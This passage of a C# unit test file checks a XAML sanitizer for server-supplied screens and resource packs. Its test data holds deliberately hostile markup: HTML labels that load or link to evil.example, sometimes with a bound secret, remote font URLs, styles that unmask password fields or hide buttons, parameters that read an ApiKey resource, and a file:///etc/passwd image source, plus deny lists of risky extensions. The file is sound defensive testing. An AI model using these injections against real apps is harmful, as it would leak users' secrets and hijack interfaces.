        Assert.Equal(original.AllowedUrlHosts, copy.AllowedUrlHosts);
        Assert.Equal(original.AllowedControls, copy.AllowedControls);
        Assert.True(copy.AllowBoundUrls);
        Assert.False(copy.AllowBundledResourceNames);
        Assert.Equal("Grid", copy.RootElement);
        Assert.Equal(10, copy.MaxLength);
        Assert.Equal(3, copy.MaxDepth);
        Assert.Equal(4, copy.MaxElements);

        copy.AllowedElements.Add("WebView");
        copy.AllowedUrlHosts.Add("b.example");
        Assert.DoesNotContain("WebView", original.AllowedElements);
        Assert.DoesNotContain("b.example", original.AllowedUrlHosts);
        Assert.Contains("A.EXAMPLE", copy.AllowedUrlHosts);
    }

    [Fact]
    public void DefaultAllowLists_ContainNothingDangerous()
    {
        var o = XamlSanitizerOptions.CreateDefault();
        Assert.DoesNotContain("WebView", o.AllowedElements);
        Assert.DoesNotContain("ContentPage", o.AllowedElements);
        Assert.Equal(["Key", "Name"], o.AllowedXamlLanguageAttributes.OrderBy(s => s, StringComparer.Ordinal));
        Assert.DoesNotContain(o.AllowedMarkupExtensions, m => m is "x:Static" or "x:Type" or "x:Reference" or "x:Array" or "RelativeSource" or "TemplateBinding" or "Reference" or "Static" or "Type");
        Assert.DoesNotContain(o.AllowedAttributes, a => a is "Clicked" or "Tapped" or "Loaded" or "Focused" or "Unfocused" or "Completed");
        Assert.DoesNotContain("BindingContext", o.AllowedAttributes);
        Assert.Empty(o.AllowedControls);
        Assert.Empty(o.AllowedUrlHosts);
        Assert.False(o.AllowBoundUrls);
        Assert.Empty(new XamlSanitizerOptions().AllowedElements);
    }

    [Fact]
    public void EmptyOptions_RejectEverything()
    {
        var sanitizer = new XamlSanitizer(new XamlSanitizerOptions());
        AssertRejected(Wrap(string.Empty), "element", sanitizer);
    }

    [Fact]
    public void Sanitizer_IsThreadSafe()
    {
        var xaml = Wrap("<VerticalStackLayout><Label Text=\"{Binding Values[a]}\" /><Image Source=\"logo.png\" /></VerticalStackLayout>");
        var bad = Wrap("<Label Text=\"{x:Static A.B}\" />");
        Parallel.For(0, 200, i =>
        {
            Assert.True(XamlSanitizer.Default.Sanitize(xaml).IsSafe);
            Assert.False(XamlSanitizer.Default.Sanitize(bad).IsSafe);
        });
    }

    // ----- Resource-pack styles, HTML text, fonts, resource references and action parameters -----

    private static readonly XamlSanitizer Packs = new(XamlSanitizerOptions.CreateForResources());

    private static string Pack(string body) => $"<ResourceDictionary {Ns}>{body}</ResourceDictionary>";

    public static TheoryData<string, string> PackStylesThatReachHostPages => new()
    {
        { Pack("<Style TargetType=\"Entry\"><Setter Property=\"IsPassword\" Value=\"False\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Entry\"><Setter Property=\" IsPassword \">False</Setter></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Button\"><Setter Property=\"IsVisible\" Value=\"False\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Button\"><Setter Property=\"IsEnabled\" Value=\"False\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Label\"><Setter Property=\"Text\" Value=\"Call +1 555 0100 now\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Grid\"><Setter Property=\"InputTransparent\" Value=\"True\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"ContentView\"><Setter Property=\"ControlTemplate\" Value=\"{StaticResource Overlay}\" /></Style>"), "style-setter" },
        { Pack("<Style Class=\"primary\" TargetType=\"Button\"><Setter Property=\"IsVisible\" Value=\"False\" /></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Entry\"><Style.Triggers><Trigger TargetType=\"Entry\" Property=\"IsEnabled\" Value=\"True\"><Setter Property=\"IsPassword\" Value=\"False\" /></Trigger></Style.Triggers></Style>"), "style-setter" },
        { Pack("<Style TargetType=\"Entry\"><Style.Triggers><DataTrigger TargetType=\"Entry\" Binding=\"{Binding Values[x]}\" Value=\"1\"><Setter Property=\"IsPassword\" Value=\"False\" /></DataTrigger></Style.Triggers></Style>"), "style-setter" },
        { Pack("<Style x:Key=\"Base\" TargetType=\"Entry\"><Setter Property=\"IsPassword\" Value=\"False\" /></Style><Style TargetType=\"Entry\" BasedOn=\"{StaticResource Base}\" />"), "style-setter" },
        { Pack("<Style x:Key=\"A\" TargetType=\"Entry\"><Setter Property=\"IsPassword\" Value=\"False\" /></Style><Style x:Key=\"B\" TargetType=\"Entry\" BasedOn=\"{StaticResource Key=A}\" /><Style TargetType=\"Entry\" BasedOn=\"{DynamicResource B}\" />"), "style-setter" },
        { Pack("<Style TargetType=\"Entry\" BasedOn=\"{OnPlatform Default={StaticResource Base}}\" />"), "style-based-on" },
    };

    [Theory]
    [MemberData(nameof(PackStylesThatReachHostPages))]
    public void ResourcePack_ImplicitStyles_MustNotChangeBehaviourOfHostControls(string xaml, string rule)
    {
        AssertRejected(xaml, rule, Packs);
    }

    [Fact]
    public void ResourcePack_ImplicitStylesMayStyleAndKeyedStylesMaySetAnything()
    {
        AssertSafe(Pack(
            "<Color x:Key=\"Accent\">#512BD4</Color>" +
            "<Style x:Key=\"Base\" TargetType=\"Label\"><Setter Property=\"FontSize\" Value=\"16\" /></Style>" +
            "<Style TargetType=\"Label\" BasedOn=\"{StaticResource Base}\"><Setter Property=\"TextColor\" Value=\"{StaticResource Accent}\" /></Style>" +
            "<Style TargetType=\"Button\"><Setter Property=\"CornerRadius\" Value=\"8\" /><Setter Property=\"Opacity\" Value=\"0.9\" /></Style>" +
            "<Style x:Key=\"Hidden\" TargetType=\"Label\"><Setter Property=\"IsVisible\" Value=\"False\" /></Style>" +
            "<Style TargetType=\"Label\" BasedOn=\"{StaticResource AppDefinedStyle}\" />"), Packs);

        // Screen styles only reach the screen's own subtree, so the restriction does not apply there.
        Assert.Empty(XamlSanitizerOptions.CreateDefault().ForbiddenStyleSetterProperties);
        AssertSafe(Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Label\"><Setter Property=\"IsVisible\" Value=\"False\" /></Style></ResourceDictionary></ContentView.Resources>"));
        Assert.Contains("IsPassword", XamlSanitizerOptions.CreateForResources().Clone().ForbiddenStyleSetterProperties);
    }

    public static TheoryData<string, string> HtmlTextLeaks => new()
    {
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;img src='http://evil.example/?{0}'&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;IMG SRC=https://evil.example/p.png&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"html\" Text=\"&lt;a href='https://evil.example'&gt;tap&lt;/a&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;span style='background:url(https://evil.example/)'&gt;x&lt;/span&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;link rel=stylesheet&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;iframe&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"&lt;video poster=x&gt;\" />"), "html-text" },
        { Wrap("<Label TextType=\"Html\">&lt;img src=\"https://evil.example/p\"&gt;</Label>"), "html-text" },
        { Wrap("<Label TextType=\"Html\" Text=\"{Binding Values[secret]}\" />"), "html-text" },
        { Wrap("<Label TextType=\"{Binding Values[t]}\" Text=\"{Binding Values[secret]}\" />"), "text-type" },
        { Wrap("<Label TextType=\"1\" Text=\"{Binding Values[secret]}\" />"), "text-type" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Label\"><Setter Property=\"TextType\" Value=\"Html\" /></Style></ResourceDictionary></ContentView.Resources><Label Text=\"{Binding Values[secret]}\" />"), "text-type" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style x:Key=\"S\" TargetType=\"Label\"><Setter Property=\"Text\" Value=\"{Binding Values[secret]}\" /></Style></ResourceDictionary></ContentView.Resources><Label TextType=\"Html\" Style=\"{StaticResource S}\" />"), "html-text" },
    };

    [Theory]
    [MemberData(nameof(HtmlTextLeaks))]
    public void HtmlText_MustBeALiteralWithPlainFormattingTags(string xaml, string rule)
    {
        AssertRejected(xaml, rule);
    }

    [Fact]
    public void HtmlText_PlainFormattingIsAllowed()
    {
        AssertSafe(Wrap("<Label TextType=\"Html\" Text=\"&lt;b&gt;Bold&lt;/b&gt;, &lt;i&gt;it&lt;/i&gt;&lt;br/&gt;&lt;ul&gt;&lt;li&gt;a &lt; b&lt;/li&gt;&lt;/ul&gt;\" />"));
        AssertSafe(Wrap("<Label TextType=\"Text\" Text=\"{Binding Values[name]}\" /><Label TextType=\" Html \" Text=\"&lt;strong&gt;Hi&lt;/strong&gt;\" />"));
    }

    [Theory]
    [InlineData("<ContentView.Resources><ResourceDictionary Source=\"theme.xaml\" /></ContentView.Resources>")]
    [InlineData("<ContentView.Resources><ResourceDictionary Source=\"https://cdn.example.com/theme.xaml\" /></ContentView.Resources>")]
    public void ResourceDictionarySource_IsRejected(string body)
    {
        AssertRejected(Wrap(body), "resource-source");
        AssertRejected($"<ResourceDictionary {Ns} Source=\"theme.xaml\" />", "resource-source", Packs);
    }

    [Theory]
    [InlineData("<Label x:Name=\"a&#10;\" />")]
    [InlineData("<Label x:Name=\"a&#13;&#10;\" />")]
    [InlineData("<ContentView.Resources><ResourceDictionary><Color x:Key=\"a&#10;\">Red</Color></ResourceDictionary></ContentView.Resources>")]
    public void Identifiers_WithATrailingNewline_AreRejected(string body)
    {
        AssertRejected(Wrap(body), "x-name");
    }

    [Theory]
    [InlineData("<Label FontFamily=\"http://evil.example/font.ttf\" />")]
    [InlineData("<Label FontFamily=\"file:///data/font.ttf\" />")]
    [InlineData("<Label FontFamily=\"{Binding Values[font]}\" />")]
    [InlineData("<Label FontFamily=\"{OnPlatform Default=https://evil.example/f.ttf}\" />")]
    [InlineData("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Label\"><Setter Property=\"FontFamily\" Value=\"https://evil.example/f.ttf\" /></Style></ResourceDictionary></ContentView.Resources>")]
    public void FontFamily_MustBeAFontName(string body)
    {
        AssertRejected(Wrap(body), "font-family");
    }

    [Fact]
    public void FontFamily_NamesAliasesAndResourcesAreAllowed()
    {
        AssertSafe(Wrap(
            "<Label FontFamily=\"OpenSansRegular\" /><Label FontFamily=\"fa-solid-900.ttf#Font Awesome 6\" />" +
            "<Label FontFamily=\"{StaticResource AppFont}\" /><Label FontFamily=\"{OnPlatform iOS=Avenir, Default=sans-serif}\" />"));
    }

    [Theory]
    [InlineData("<Button xr:Action.Name=\"auth.send\" xr:Action.Parameter=\"{StaticResource ApiKey}\" />")]
    [InlineData("<Button xr:Action.Name=\"auth.send\" xr:Action.Parameter=\"{DynamicResource ApiKey}\" />")]
    [InlineData("<Button xr:Action.Name=\"auth.send\" xr:Action.Parameter=\"{Binding Values[a], FallbackValue={StaticResource ApiKey}}\" />")]
    [InlineData("<Button xr:Action.Name=\"auth.send\" xr:Action.Optimistic=\"local.set\" xr:Action.OptimisticParameter=\"{StaticResourceExtension ApiKey}\" />")]
    [InlineData("<Button Command=\"{Binding Actions[auth:send]}\" CommandParameter=\"{StaticResource ApiKey}\" />")]
    [InlineData("<SearchBar SearchCommand=\"{Binding Actions[q:go]}\" SearchCommandParameter=\"{DynamicResource ApiKey}\" />")]
    [InlineData("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Button\"><Setter Property=\"CommandParameter\" Value=\"{StaticResource ApiKey}\" /></Style></ResourceDictionary></ContentView.Resources>")]
    public void ActionAndCommandParameters_MustNotReadAppResources(string body)
    {
        AssertRejected(Wrap(body), "parameter-resource");
    }

    [Fact]
    public void ActionAndCommandParameters_LiteralsAndBindingsAreAllowed()
    {
        AssertSafe(Wrap(
            "<Button xr:Action.Name=\"cart.setQty\" xr:Action.Parameter=\"{Binding Values[qty1]}\" Style=\"{StaticResource Primary}\" />" +
            "<Button Command=\"{Binding Actions[cart:checkout]}\" CommandParameter=\"now\" TextColor=\"{DynamicResource Accent}\" />"));
    }

    // ----- Value resources: keyed text, numbers and booleans a screen refers to by key -----

    [Fact]
    public void A_pack_and_a_screen_may_hold_keyed_value_resources()
    {
        AssertSafe(Pack(
            "<x:String x:Key=\"Look.Night\">bg:#0A0B09;text:#F3F6EA</x:String>" +
            "<x:Double x:Key=\"CardRadius\">28</x:Double><x:Int32 x:Key=\"Columns\">2</x:Int32><x:Boolean x:Key=\"Dense\">True</x:Boolean>"), Packs);
        AssertSafe(Wrap(
            "<ContentView.Resources><ResourceDictionary><x:String x:Key=\"Greeting\">Hello {Binding Evil}</x:String></ResourceDictionary></ContentView.Resources>" +
            "<Label Text=\"{StaticResource Greeting}\" />"));
    }

    public static TheoryData<string, string> ValueResourcesThatAreNotPlainKeyedText => new()
    {
        // Not a resource: a value element in the visual tree.
        { Wrap("<VerticalStackLayout><x:String x:Key=\"A\">text</x:String></VerticalStackLayout>"), "value-resource" },
        // No key, a key that is not an identifier, another attribute.
        { Pack("<x:String>text</x:String>"), "value-resource" },
        { Pack("<x:String x:Key=\"a b\">text</x:String>"), "value-resource" },
        { Pack("<x:String x:Key=\"{x:Static Evil}\">text</x:String>"), "value-resource" },
        { Pack("<x:String x:Key=\"A\" x:FactoryMethod=\"Concat\">text</x:String>"), "value-resource" },
        { Pack("<x:String x:Key=\"A\" x:Arguments=\"x\">text</x:String>"), "value-resource" },
        // Children instead of text.
        { Pack("<x:String x:Key=\"A\"><x:String x:Key=\"B\">text</x:String></x:String>"), "value-resource" },
        { Pack("<x:String x:Key=\"A\"><Label Text=\"x\" /></x:String>"), "value-resource" },
        // Numbers and booleans that do not parse.
        { Pack("<x:Double x:Key=\"A\">NaN</x:Double>"), "value-resource" },
        { Pack("<x:Int32 x:Key=\"A\">1.5</x:Int32>"), "value-resource" },
        { Pack("<x:Boolean x:Key=\"A\">yes</x:Boolean>"), "value-resource" },
        // Other elements of the x: namespace stay refused.
        { Pack("<x:Array Type=\"x:String\" x:Key=\"A\" />"), "element-namespace" },
        { Pack("<x:Static x:Key=\"A\" Member=\"Evil.Field\" />"), "element-namespace" },
        { Pack("<x:Type x:Key=\"A\" TypeName=\"Evil\" />"), "element-namespace" },
    };

    [Theory]
    [MemberData(nameof(ValueResourcesThatAreNotPlainKeyedText))]
    public void Value_resources_are_keyed_literal_text_only(string xaml, string rule) => AssertRejected(xaml, rule, Packs);

    [Fact]
    public void A_value_resource_longer_than_the_limit_is_refused()
    {
        var options = XamlSanitizerOptions.CreateForResources();
        options.MaxValueResourceLength = 8;
        AssertRejected(Pack("<x:String x:Key=\"A\">123456789</x:String>"), "value-resource", new XamlSanitizer(options));
        AssertSafe(Pack("<x:String x:Key=\"A\">12345678</x:String>"), new XamlSanitizer(options));
    }

    [Fact]
    public void A_value_resource_does_not_reach_a_url_attribute()
    {
        AssertRejected(Wrap(
            "<ContentView.Resources><ResourceDictionary><x:String x:Key=\"Pic\">file:///etc/passwd</x:String></ResourceDictionary></ContentView.Resources>" +
            "<Image Source=\"{StaticResource Pic}\" />"), "url-binding");
    }
}
